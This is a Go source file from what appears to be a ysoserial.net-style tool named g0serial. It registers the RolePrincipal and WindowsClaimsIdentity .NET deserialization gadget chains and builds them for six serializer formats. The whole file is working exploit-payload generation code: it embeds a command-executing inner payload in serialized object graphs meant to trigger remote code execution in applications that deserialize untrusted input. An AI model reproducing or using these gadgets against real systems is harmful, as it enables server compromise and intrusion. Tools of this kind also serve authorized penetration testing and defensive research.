package gadget

import (
	"encoding/base64"
	"fmt"

	"g0serial/internal/escape"
	"g0serial/internal/model"
	"g0serial/internal/nrbf"
	"g0serial/internal/spec"
)

func init() {
	Register(&RolePrincipal{})
	Register(&WindowsClaimsIdentity{})
}

const (
	rpAQN   = "System.Web.Security.RolePrincipal, System.Web, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b03f5f7f11d50a3a"
	rpField = "System.Security.ClaimsPrincipal.Identities"
	wciAQN  = "Microsoft.IdentityModel.Claims.WindowsClaimsIdentity, Microsoft.IdentityModel, Version=3.5.0.0, Culture=neutral, PublicKeyToken=31bf3856ad364e35"
	wciAsm  = "Microsoft.IdentityModel, Version=3.5.0.0, Culture=neutral, PublicKeyToken=31bf3856ad364e35"
)

// roleprincipal
type RolePrincipal struct{}

func (*RolePrincipal) Name() string { return "RolePrincipal" }

func (*RolePrincipal) SupportedFormatters() []string {
	return []string{
		spec.FormatterBinaryFormatter, spec.FormatterLosFormatter,
		spec.FormatterJsonNet, spec.FormatterDataContract,
		spec.FormatterNetDataContractSerializer, spec.FormatterSoapFormatter,
	}
}

func (g *RolePrincipal) Build(formatter string, cmd spec.Command, opts spec.Options) (model.Node, error) {
	inner, err := innerBF("TextFormattingRunProperties", cmd, opts)
	if err != nil {
		return nil, err
	}
	b64 := base64.StdEncoding.EncodeToString(inner)

	switch formatter {
	case spec.FormatterBinaryFormatter, spec.FormatterLosFormatter:
		w := nrbf.NewRaw()
		w.Header()
		w.Library(2, "System.Web, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b03f5f7f11d50a3a")
		w.ClassWithMembersAndTypes(1, "System.Web.Security.RolePrincipal",
			[]string{rpField}, []byte{1}, [][]byte{nil}, 2)
		w.String(5, b64)
		return w.Bytes(), nil

	case spec.FormatterJsonNet:
		t := `{
                    '$type': '` + rpAQN + `',
                    '` + rpField + `': '` + escape.JSONSingleQuoted(b64) + `'
                }`
		if opts.UseSimpleType {
			t = replaceAll(t, rpAQN, model.ParseTypeRef(rpAQN).AQN(true))
		}
		return renderRaw(t, opts, false), nil

	case spec.FormatterDataContract:
		t := `<root type="` + rpAQN + `">
    <RolePrincipal xmlns:i="http://www.w3.org/2001/XMLSchema-instance" xmlns:x="http://www.w3.org/2001/XMLSchema" xmlns="http://schemas.datacontract.org/2004/07/System.Web.Security">
      <` + rpField + ` i:type="x:string" xmlns="""">` + b64 + `</` + rpField + `>
       </RolePrincipal>
</root>
`
		return renderRaw(t, opts, true), nil

	case spec.FormatterNetDataContractSerializer:
		t := `<root>
<w xmlns:i="http://www.w3.org/2001/XMLSchema-instance" z:Type="System.Web.Security.RolePrincipal" z:Assembly="System.Web, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b03f5f7f11d50a3a" xmlns:z="http://schemas.microsoft.com/2003/10/Serialization/" xmlns="""">
  <` + rpField + ` z:Type="System.String" z:Assembly="0" >` + b64 + `</` + rpField + `>
</w>
</root>
`
		return renderRaw(t, opts, true), nil

	case spec.FormatterSoapFormatter:
		body := fmt.Sprintf(`<a1:RolePrincipal id="ref-1" xmlns:a1="http://schemas.microsoft.com/clr/nsassem/System.Web.Security/System.Web%%2C%%20Version%%3D4.0.0.0%%2C%%20Culture%%3Dneutral%%2C%%20PublicKeyToken%%3Db03f5f7f11d50a3a">
      <System.Security.ClaimsPrincipal.Identities xsi:type="xsd:string" xmlns="""">%s</System.Security.ClaimsPrincipal.Identities>
    </a1:RolePrincipal>`, b64)
		return renderRaw(fmt.Sprintf(soapEnvelope, body), opts, true), nil

	default:
		return nil, fmt.Errorf("RolePrincipal does not support formatter %q", formatter)
	}
}

// tres variantes
type WindowsClaimsIdentity struct{}

func (*WindowsClaimsIdentity) Name() string { return "WindowsClaimsIdentity" }

func (*WindowsClaimsIdentity) SupportedFormatters() []string {
	return []string{
		spec.FormatterBinaryFormatter, spec.FormatterLosFormatter,
		spec.FormatterJsonNet, spec.FormatterDataContract,
		spec.FormatterNetDataContractSerializer, spec.FormatterSoapFormatter,
	}
}

func wciField(variant int) string {
	switch variant {
	case 2:
		return "System.Security.ClaimsIdentity.actor"
	case 3:
		return "System.Security.ClaimsIdentity.bootstrapContext"
	default:
		return "_actor"
	}
}

func (g *WindowsClaimsIdentity) Build(formatter string, cmd spec.Command, opts spec.Options) (model.Node, error) {
	inner, err := innerBF("TextFormattingRunProperties", cmd, opts)
	if err != nil {
		return nil, err
	}
	b64 := base64.StdEncoding.EncodeToString(inner)
	field := wciField(opts.Variant)

	switch formatter {
	case spec.FormatterBinaryFormatter, spec.FormatterLosFormatter:
		w := nrbf.NewRaw()
		w.Header()
		if opts.Variant == 1 {
			w.SystemClassWithMembersAndTypes(1, "Microsoft.IdentityModel.Claims.WindowsClaimsIdentity",
				[]string{"_actor", "m_userToken", "_label", "_nameClaimType", "_roleClaimType"},
				[]byte{1, 2, 2, 2, 2}, [][]byte{nil, nil, nil, nil, nil})
			w.String(5, b64)
			for i := 0; i < 4; i++ {
				w.NullMultiple256(1)
			}
		} else {
			w.SystemClassWithMembersAndTypes(1, "Microsoft.IdentityModel.Claims.WindowsClaimsIdentity",
				[]string{field}, []byte{1}, [][]byte{nil})
			w.String(5, b64)
		}
		return w.Bytes(), nil

	case spec.FormatterJsonNet:
		t := `{
                    '$type': '` + wciAQN + `',
                    '` + field + `': '` + escape.JSONSingleQuoted(b64) + `'
                }`
		if opts.UseSimpleType {
			t = replaceAll(t, wciAQN, model.ParseTypeRef(wciAQN).AQN(true))
		}
		return renderRaw(t, opts, false), nil

	case spec.FormatterDataContract:
		t := `<root type="` + wciAQN + `">
    <WindowsClaimsIdentity xmlns:i="http://www.w3.org/2001/XMLSchema-instance" xmlns:x="http://www.w3.org/2001/XMLSchema" xmlns="http://schemas.datacontract.org/2004/07/Microsoft.IdentityModel.Claims">
      <` + field + ` i:type="x:string" xmlns="""">` + b64 + `</` + field + `>
       </WindowsClaimsIdentity>
</root>
`
		return renderRaw(t, opts, true), nil

	case spec.FormatterNetDataContractSerializer:
		var t string
		if opts.Variant == 1 {
			t = `<root>
<w xmlns:i="http://www.w3.org/2001/XMLSchema-instance" z:Type="Microsoft.IdentityModel.Claims.WindowsClaimsIdentity" z:Assembly="` + wciAsm + `" xmlns:z="http://schemas.microsoft.com/2003/10/Serialization/" xmlns="""">
  <_actor z:Type="System.String" z:Assembly="0" >` + b64 + `</_actor>
  <m_userToken z:Type="System.IntPtr" z:Assembly="0" xmlns="""">
    <value z:Type="System.Int64" z:Assembly="0">0</value>
  </m_userToken>
  <_label i:nil="true"/>
  <_nameClaimType i:nil="true"/>
  <_roleClaimType i:nil="true"/>
</w>
</root>
`
		} else {
			t = `<root>
<w xmlns:i="http://www.w3.org/2001/XMLSchema-instance" z:Type="Microsoft.IdentityModel.Claims.WindowsClaimsIdentity" z:Assembly="` + wciAsm + `" xmlns:z="http://schemas.microsoft.com/2003/10/Serialization/" xmlns="""">
  <` + field + ` z:Type="System.String" z:Assembly="0">` + b64 + `</` + field + `>
</w>
</root>
`
		}
		return renderRaw(t, opts, true), nil

	case spec.FormatterSoapFormatter:
		body := fmt.Sprintf(`<a1:WindowsClaimsIdentity id="ref-1" xmlns:a1="http://schemas.microsoft.com/clr/nsassem/Microsoft.IdentityModel.Claims/Microsoft.IdentityModel, Version=3.5.0.0, Culture=neutral, PublicKeyToken=31bf3856ad364e35">
      <%s xsi:type="xsd:string" xmlns="""">%s</%s>
    </a1:WindowsClaimsIdentity>`, field, b64, field)
		return renderRaw(fmt.Sprintf(soapEnvelope, body), opts, true), nil

	default:
		return nil, fmt.Errorf("WindowsClaimsIdentity does not support formatter %q", formatter)
	}
}
